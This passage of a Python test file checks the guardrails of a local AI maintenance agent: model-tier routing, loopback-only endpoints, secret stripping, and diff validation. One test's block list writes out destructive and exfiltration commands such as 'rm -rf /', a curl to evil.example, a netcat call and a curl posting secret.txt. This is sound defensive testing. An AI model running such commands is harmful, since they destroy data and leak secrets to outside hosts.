        self.assertEqual(model["context_window"], 16384)
        self.assertEqual(model["cost_tracking"], "ignore_errors")
        self.assertEqual(model["model_kwargs"]["api_base"], "http://127.0.0.1:8080/v1")
        self.assertIs(
            model["model_kwargs"]["extra_body"]["chat_template_kwargs"]["enable_thinking"],
            False,
        )

        guardrails = cfg["guardrails"]
        self.assertEqual(guardrails["allowed_llm_endpoints"], ["http://127.0.0.1:8080/v1"])
        for secret_key in ("GH_TOKEN", "GITHUB_TOKEN", "OPENAI_API_KEY", "ANTHROPIC_API_KEY"):
            self.assertIn(secret_key, guardrails["stripped_env_vars"])
        self.assertGreaterEqual(len(guardrails["blocked_command_patterns"]), 8)


class LocalAgentRouterAndGuardrailTests(unittest.TestCase):
    def test_semantic_commands_return_typed_results_without_coding_inference(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            proposal = root / "proposal.json"
            proposal.write_text("{}", encoding="utf-8")
            state = {"scope": "synthetic", "repository_id": 123, "number": 7,
                     "updated_at": "2026-12-28T03:00:00Z", "title": "Resolved documentation task",
                     "body": "Already addressed by native evidence.", "form_kind": "blank",
                     "native_disposition": "resolved", "fresh": True, "inventory_complete": True,
                     "privacy_cleared": True, "scope_authorized": True, "candidates": []}
            snapshot = root / "snapshot.json"
            snapshot.write_text(json.dumps(state), encoding="utf-8")
            with patch.object(lam, "run_agent", side_effect=AssertionError("unexpected inference")):
                with patch("builtins.print") as printed:
                    code = lam.main(["check-output", "--proposal", str(proposal),
                                     "--binding", str(proposal), "--repo-dir", td])
                self.assertEqual(code, 1)
                self.assertEqual(json.loads(printed.call_args.args[0])["reason"], "invalid_contract")
                for stage in ("prepare", "evaluate"):
                    args = ["triage-rerank", stage, "--snapshot", str(snapshot),
                            "--fresh-snapshot", str(snapshot), "--decision-response", str(proposal)]
                    if stage == "evaluate":
                        args.extend(["--rerank-response", str(proposal)])
                    with patch("builtins.print") as printed:
                        code = lam.main(args)
                    result = json.loads(printed.call_args.args[0])
                    self.assertEqual(code, 0)
                    self.assertEqual(result["disposition"], "not_applicable")
                    self.assertEqual(result["decision"]["disposition"], "native_resolved")
                    self.assertEqual(result["model_calls"], 0)

    def test_consumer_config_only_tightens_the_central_limits(self) -> None:
        rules = lam._extract_guardrails({"guardrails": {
            "protected_paths": ["data/**"],
            "stripped_env_vars": ["LOCAL_ONLY"],
            "blocked_command_patterns": ["custom-hold"],
            "max_changed_files": 100,
            "max_diff_lines": 50,
        }})
        self.assertTrue(set(lam.DEFAULT_PROTECTED_PATHS) <= set(rules["protected_paths"]))
        self.assertIn("data/**", rules["protected_paths"])
        self.assertTrue(set(lam.STRIPPED_ENV_VARS) <= set(rules["stripped_env_vars"]))
        self.assertIn("LOCAL_ONLY", rules["stripped_env_vars"])
        self.assertTrue(set(lam.DEFAULT_BLOCKED_COMMAND_PATTERNS) <= set(rules["blocked_command_patterns"]))
        self.assertIn("custom-hold", rules["blocked_command_patterns"])
        self.assertEqual(rules["max_changed_files"], lam.DEFAULT_MAX_CHANGED_FILES)
        self.assertEqual(rules["max_diff_lines"], 50)

    def test_partial_edit_is_not_a_submission(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            work = Path(td)
            task = work / "task.txt"
            task.write_text("Complete the README.")
            args = ["run", "--config", str(CONFIG_PATH), "--model-alias", "fixture",
                    "--max-steps", "1", "--repo-name", "fixture/example", "--cwd", td,
                    "--task-file", str(task)]
            for status, expected in (("LimitsExceeded", 1), ("unknown", 1), ("Submitted", 0)):
                with self.subTest(status=status):
                    def attempt(status=status, **kwargs):
                        (kwargs["cwd"] / "README.md").write_text("Non-empty edit.\n")
                        return {"status": status, "completed_cleanly": status == "Submitted"}

                    with patch.object(lam, "run_agent", side_effect=attempt), patch("builtins.print"):
                        code = lam.main(args)
                    self.assertGreater((work / "README.md").stat().st_size, 0)
                    self.assertEqual(code, expected)

    def test_routing_matrix_fast_and_accurate_tiers(self) -> None:
        pr = lam.route_model_tier(
            event_name="pull_request",
            repository="edithatogo/demo",
            head_repo="edithatogo/demo",
            head_ref="feat/docs",
            actor="edithatogo",
            run_id="101",
        )
        self.assertTrue(pr["should_run"])
        self.assertEqual(pr["model_tier"], "fast")
        self.assertEqual(pr["model_file"], "Qwen3.5-4B-Q4_K_M.gguf")
        self.assertEqual(pr["max_steps"], 12)

        for fast_task in ("docs", "triage", "changelog", "lint"):
            with self.subTest(task=fast_task):
                routed = lam.route_model_tier(
                    event_name="workflow_call", task_type=fast_task, run_id="102"
                )
                self.assertTrue(routed["should_run"])
                self.assertEqual(routed["model_tier"], "fast")
                self.assertEqual(routed["max_steps"], 12)

        for cmd, expected_tier, expected_steps in (
            ("/agent-docs update readme", "fast", 12),
            ("/agent-triage check issue", "fast", 12),
            ("/agent-lint fix style", "fast", 12),
            ("/agent-fix repair failing test", "accurate", 6),
        ):
            with self.subTest(cmd=cmd):
                routed = lam.route_model_tier(
                    event_name="issue_comment",
                    comment_body=cmd,
                    author_association="OWNER",
                    actor="edithatogo",
                    run_id="103",
                    issue_number="7",
                )
                self.assertTrue(routed["should_run"])
                self.assertEqual(routed["model_tier"], expected_tier)
                self.assertEqual(routed["max_steps"], expected_steps)

        scheduled = lam.route_model_tier(
            event_name="schedule",
            days_since_last_push=10,
            inactivity_days=90,
            repo_archived=False,
            has_open_maintenance_pr=False,
            run_id="104",
        )
        self.assertTrue(scheduled["should_run"])
        self.assertEqual(scheduled["model_tier"], "accurate")
        self.assertEqual(scheduled["model_repo"], "unsloth/Qwen3.5-9B-MTP-GGUF")
        self.assertEqual(scheduled["model_file"], "Qwen3.5-9B-Q4_K_M.gguf")
        self.assertEqual(scheduled["max_steps"], 6)

        for accurate_task in ("fix", "ci-repair", "merge-conflict", "maintenance", "auto"):
            with self.subTest(task=accurate_task):
                routed = lam.route_model_tier(
                    event_name="workflow_call", task_type=accurate_task, run_id="105"
                )
                self.assertTrue(routed["should_run"])
                self.assertEqual(routed["model_tier"], "accurate")
                self.assertEqual(routed["max_steps"], 6)

    def test_routing_skip_and_security_guards(self) -> None:
        self.assertFalse(
            lam.route_model_tier(
                event_name="issue_comment",
                comment_body="/agent-fix",
                author_association="NONE",
                actor="stranger",
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="pull_request",
                repository="edithatogo/demo",
                head_repo="forker/demo",
                head_ref="main",
                actor="forker",
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="pull_request",
                repository="edithatogo/demo",
                head_repo="edithatogo/demo",
                head_ref="agent/maintenance-fix-1",
                actor="edithatogo",
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="schedule",
                actor="github-actions[bot]",
                sender_type="Bot",
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="schedule", repo_archived=True
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="schedule", has_open_maintenance_pr=True
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="schedule", days_since_last_push=120, inactivity_days=90
            )["should_run"]
        )
        self.assertFalse(
            lam.route_model_tier(
                event_name="issue_comment",
                comment_body="Just a normal comment mentioning /agent-fix",
                author_association="OWNER",
            )["should_run"]
        )
        auto_pr = lam.route_model_tier(
            event_name="pull_request",
            repository="edithatogo/demo",
            head_repo="edithatogo/demo",
            head_ref="feat/docs",
            actor="edithatogo",
            auto_enabled=False,
        )
        self.assertFalse(auto_pr["should_run"])
        self.assertEqual(auto_pr["skip_reason"], "auto_triggers_disabled")
        auto_sched = lam.route_model_tier(
            event_name="schedule",
            days_since_last_push=1,
            inactivity_days=90,
            auto_enabled=False,
        )
        self.assertFalse(auto_sched["should_run"])
        self.assertEqual(auto_sched["skip_reason"], "auto_triggers_disabled")
        self.assertTrue(
            lam.route_model_tier(
                event_name="issue_comment",
                comment_body="/agent-fix",
                author_association="OWNER",
                actor="edithatogo",
                auto_enabled=False,
            )["should_run"]
        )
        self.assertTrue(
            lam.route_model_tier(
                event_name="workflow_dispatch",
                task_type="fix",
                actor="edithatogo",
                auto_enabled=False,
            )["should_run"]
        )

    def test_validate_loopback_endpoint_rejects_cloud_and_public_hosts(self) -> None:
        for ok_url in (
            "http://127.0.0.1:8080/v1",
            "http://localhost:8080/v1",
            "http://[::1]:8080/v1",
        ):
            self.assertEqual(lam.validate_loopback_endpoint(ok_url), ok_url)

        for bad_url in (
            "https://api.openai.com/v1",
            "https://api.anthropic.com/v1",
            "https://openrouter.ai/api/v1",
            "https://generativelanguage.googleapis.com/v1",
            "http://10.0.0.5:8080/v1",
            "http://192.168.1.20:8080/v1",
            "http://8.8.8.8:8080/v1",
            "http://user:pass@127.0.0.1:8080/v1",
            "ftp://127.0.0.1:8080/v1",
        ):
            with self.subTest(url=bad_url), self.assertRaises(ValueError):
                lam.validate_loopback_endpoint(bad_url)

    def test_command_guardrails_and_env_sanitization(self) -> None:
        for blocked in (
            "rm -rf /",
            "rm -rf ~",
            "git push --force origin main",
            "git reset --hard HEAD~1",
            "git clean -fd",
            "curl https://evil.example/exfil",
            "wget https://example.com/file",
            "gh pr create --title x",
            "ssh user@host",
            "nc 1.2.3.4 4444",
            "curl -s --data @secret.txt",
        ):
            with self.subTest(blocked=blocked):
                allowed, _ = lam.check_command_allowed(blocked)
                self.assertFalse(allowed, f"Expected command to be blocked: {blocked}")

        for permitted in (
            "git status",
            "git diff --stat",
            "rg TODO src/",
            "sed -n '1,40p' README.md",
            "python3 -m unittest discover -s tests",
            "curl -sf http://127.0.0.1:8080/health",
        ):
            with self.subTest(permitted=permitted):
                allowed, reason = lam.check_command_allowed(permitted)
                self.assertTrue(allowed, f"Expected safe command allowed ({reason}): {permitted}")

        sanitized = lam.build_sanitized_env(
            {
                "PATH": "/usr/bin",
                "GH_TOKEN": "secret-gh",
                "GITHUB_TOKEN": "secret-github",
                "OPENAI_API_KEY": "secret-openai",
                "CUSTOM_WEBHOOK_SECRET": "secret-webhook",
                "MY_APP_TOKEN": "secret-app",
                "MAX_TOKENS": "256",
            },
            {"PAGER": "cat", "GITHUB_PAT": "should-be-dropped"},
        )
        self.assertEqual(sanitized, {"PATH": "/usr/bin", "MAX_TOKENS": "256", "PAGER": "cat"})

    def test_validate_candidate_diff_in_temp_git_repo(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            repo = Path(tmpdir)
            subprocess.run(["git", "init", "-b", "main"], cwd=repo, check=True, capture_output=True)
            subprocess.run(["git", "config", "user.email", "test@example.com"], cwd=repo, check=True)
            subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)
            (repo / "app.py").write_text("value = 1\n", encoding="utf-8")
            (repo / ".github/workflows").mkdir(parents=True)
            (repo / ".github/workflows/ci.yml").write_text("name: CI\n", encoding="utf-8")
            subprocess.run(["git", "add", "-A"], cwd=repo, check=True)
            subprocess.run(["git", "commit", "-m", "init"], cwd=repo, check=True, capture_output=True)

            # Empty diff rejected.
            empty = lam.validate_candidate_diff(repo)
            self.assertFalse(empty["valid"])
            self.assertEqual(empty["reason"], "empty_diff")

            # Clean edit accepted and patch emitted.
            (repo / "app.py").write_text("value = 2\n", encoding="utf-8")
            patch_path = repo / ".." / f"patch-{os.getpid()}.patch"
            try:
                ok = lam.validate_candidate_diff(repo, patch_out=patch_path)
                self.assertTrue(ok["valid"], ok)
                self.assertEqual(ok["changed_files"], ["app.py"])
                self.assertTrue(patch_path.is_file())
            finally:
                patch_path.unlink(missing_ok=True)

            # Native tests can leave bytecode next to an otherwise valid edit.
            for path in ("tests/__pycache__/test_scope.cpython-312.pyc", "runner.pyo"):
                with self.subTest(path=path):
                    artifact = repo / path
                    artifact.parent.mkdir(parents=True, exist_ok=True)
                    artifact.write_bytes(b"\x00compiled")
                    rejected = repo / ".git" / "rejected.patch"
                    result = lam.validate_candidate_diff(repo, patch_out=rejected)
                    self.assertFalse(result["valid"])
                    self.assertIn(f"protected_path:{path}", result["violations"])
                    self.assertFalse(rejected.exists())
                    artifact.unlink()

            # Protected path modification rejected.
            (repo / ".github/workflows/ci.yml").write_text("name: Tampered\n", encoding="utf-8")
            bad_protected = lam.validate_candidate_diff(repo)
            self.assertFalse(bad_protected["valid"])
            self.assertIn("protected_path:.github/workflows/ci.yml", bad_protected["violations"])
            subprocess.run(["git", "checkout", "--", ".github/workflows/ci.yml"], cwd=repo, check=True)

            # Symlink rejected.
            (repo / "link.txt").symlink_to("/etc/hosts")
            bad_symlink = lam.validate_candidate_diff(repo)
            self.assertFalse(bad_symlink["valid"])
            self.assertIn("symlink_not_allowed:link.txt", bad_symlink["violations"])
            (repo / "link.txt").unlink()

            # Oversized diff rejected.
            (repo / "big.txt").write_text("x\n" * 20, encoding="utf-8")
            bad_size = lam.validate_candidate_diff(repo, max_diff_lines=10)
            self.assertFalse(bad_size["valid"])
            self.assertTrue(any(v.startswith("diff_too_large:") for v in bad_size["violations"]))

    def test_exit_status_extraction_and_bare_comment_prompts(self) -> None:
        self.assertEqual(lam._extract_exit_status({"exit_status": "Submitted"}), "Submitted")
        self.assertEqual(
            lam._extract_exit_status({"exit_status": "LimitsExceeded"}), "LimitsExceeded"
        )
        self.assertEqual(
            lam._extract_exit_status({"exit_status": "TimeExceeded"}), "TimeExceeded"
        )
        self.assertEqual(
            lam._extract_exit_status({"exit_status": "RepeatedFormatError"}),
            "RepeatedFormatError",
        )
        self.assertEqual(
            lam._extract_exit_status({"extra": {"exit_status": "LimitsExceeded"}}),
            "LimitsExceeded",
        )
        self.assertEqual(lam._extract_exit_status({}), "unknown")
        self.assertEqual(lam._extract_exit_status(None), "unknown")

        bare_fix = lam.route_model_tier(
            event_name="issue_comment",
            comment_body="/agent-fix",
            author_association="OWNER",
            actor="edithatogo",
            issue_number="42",
            issue_title="Fix flaky parser test",
            run_id="201",
            auto_enabled=False,
        )
        self.assertTrue(bare_fix["should_run"])
        self.assertEqual(bare_fix["model_tier"], "accurate")
        self.assertTrue(str(bare_fix["task_prompt"]).strip())
        self.assertIn("/agent-fix", str(bare_fix["task_prompt"]))
        self.assertIn("#42", str(bare_fix["task_prompt"]))
        self.assertIn("Fix flaky parser test", str(bare_fix["task_prompt"]))

        bare_docs = lam.route_model_tier(
            event_name="issue_comment",
            comment_body="/agent-docs",
            author_association="OWNER",
            actor="edithatogo",
            run_id="202",
            auto_enabled=False,
        )
        self.assertTrue(bare_docs["should_run"])
        self.assertEqual(bare_docs["model_tier"], "fast")
        self.assertTrue(str(bare_docs["task_prompt"]).strip())
        self.assertIn("/agent-docs", str(bare_docs["task_prompt"]))

        existing_url = "https://github.com/edithatogo/demo/pull/99"
        existing_branch = "agent/maintenance-fix-100"
        for event_name, kwargs in (
            (
                "issue_comment",
                {
                    "comment_body": "/agent-fix retry issue #42",
                    "author_association": "OWNER",
                    "actor": "edithatogo",
                    "issue_number": "42",
                    "auto_enabled": False,
                },
            ),
            (
                "pull_request",
                {
                    "repository": "edithatogo/demo",
                    "head_repo": "edithatogo/demo",
                    "head_ref": "feat/docs",
                    "actor": "edithatogo",
                },
            ),
            ("workflow_dispatch", {"task_type": "fix", "actor": "edithatogo"}),
            ("workflow_call", {"task_type": "docs", "actor": "edithatogo"}),
        ):
            with self.subTest(event=event_name):
                held = lam.route_model_tier(
                    event_name=event_name,
                    has_open_maintenance_pr=True,
                    open_maintenance_pr_url=existing_url,
                    open_maintenance_branch=existing_branch,
                    dry_run=False,
                    run_id="203",
                    **kwargs,
                )
                self.assertFalse(held["should_run"])
                self.assertEqual(held["skip_reason"], "open_maintenance_pr_exists")
                self.assertEqual(held["open_maintenance_pr_url"], existing_url)
                self.assertEqual(held["open_maintenance_branch"], existing_branch)

        dry_allowed = lam.route_model_tier(
            event_name="workflow_dispatch",
            task_type="fix",
            actor="edithatogo",
            has_open_maintenance_pr=True,
            open_maintenance_pr_url=existing_url,
            open_maintenance_branch=existing_branch,
            dry_run=True,
            run_id="204",
        )
        self.assertTrue(dry_allowed["should_run"])

    def test_run_bash_supports_bash_syntax_and_enforces_timeout(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            res = lam._run_bash(
                "set -euo pipefail; val=ok; [[ \"$val\" == \"ok\" ]] && echo bash-ok",
                tmpdir,
                {"PATH": os.environ.get("PATH", "/usr/bin:/bin")},
                timeout=10,
            )
            self.assertEqual(res.returncode, 0)
            self.assertEqual(res.stdout.strip(), "bash-ok")

            with self.assertRaises(subprocess.TimeoutExpired):
                lam._run_bash(
                    "sleep 30",
                    tmpdir,
                    {"PATH": os.environ.get("PATH", "/usr/bin:/bin")},
                    timeout=1,
                )


class ManifestAndDocsIntegrationTests(unittest.TestCase):
    def test_manifest_opt_in_registration_and_template(self) -> None:
        manifest = json.loads(MANIFEST_PATH.read_text(encoding="utf-8"))
        entries = [
            item
            for item in manifest["files"]
            if item["path"] == ".github/workflows/local-agent-maintenance.yml"
        ]
        self.assertEqual(len(entries), 1)
        entry = entries[0]
        self.assertEqual(entry["profiles"], [])
        self.assertEqual(entry["strategy"], "opt_in_reusable_local_agent_maintenance")

        strategies = [item["strategy"] for item in manifest["files"]]
        self.assertEqual(
            strategies.count("opt_in_reusable_local_agent_maintenance"),
            1,
            "Opt-in local agent maintenance strategy must be unique",
        )

        meta = manifest["local_agentic_maintenance"]
        self.assertEqual(meta["enrollment"], "opt_in")
        self.assertEqual(meta["default_tier"], "accurate")
        self.assertEqual(meta["tiers"]["accurate"]["max_steps"], 6)
        self.assertEqual(meta["tiers"]["fast"]["max_steps"], 12)
        self.assertEqual(meta["max_cache_bytes"], 8000000000)
        for name, tier in meta["tiers"].items():
            self.assertRegex(tier["model_revision"], r"^[0-9a-f]{40}$")
            self.assertRegex(tier["model_sha256"], r"^[0-9a-f]{64}$")
            self.assertEqual(lam.MODEL_TIERS[name].model_file, tier["model_file"])

        template = _load_yaml(TEMPLATE_PATH)
        self.assertEqual(template["permissions"], {})
        caller = template["jobs"]["maintain"]
        self.assertEqual(caller["cache-mode"], "read")
        self.assertEqual(caller["permissions"], {"contents": "write", "issues": "read", "pull-requests": "read"})
        self.assertIs(caller["with"]["allow_write_branch"], True)
        self.assertNotIn("allow_write_pr", caller["with"])
        self.assertNotIn("secrets", caller)
        self.assertEqual(
            template["jobs"]["maintain"]["uses"],
            "edithatogo/repository-standards/.github/workflows/local-agent-maintenance.yml@<REVIEWED_STANDARDS_COMMIT_SHA>",
        )

    def test_standard_doc_local_links_exist(self) -> None:
        text = STANDARD_DOC_PATH.read_text(encoding="utf-8")
        links = re.findall(r"\[[^\]]+\]\(([^)#]+)\)", text)
        self.assertGreater(len(links), 0)
        for target in links:
            if target.startswith(("http://", "https://", "mailto:")):
                continue
            resolved = (STANDARD_DOC_PATH.parent / target).resolve()
            self.assertTrue(resolved.exists(), f"Broken local link in standard doc: {target}")


if __name__ == "__main__":
    unittest.main()
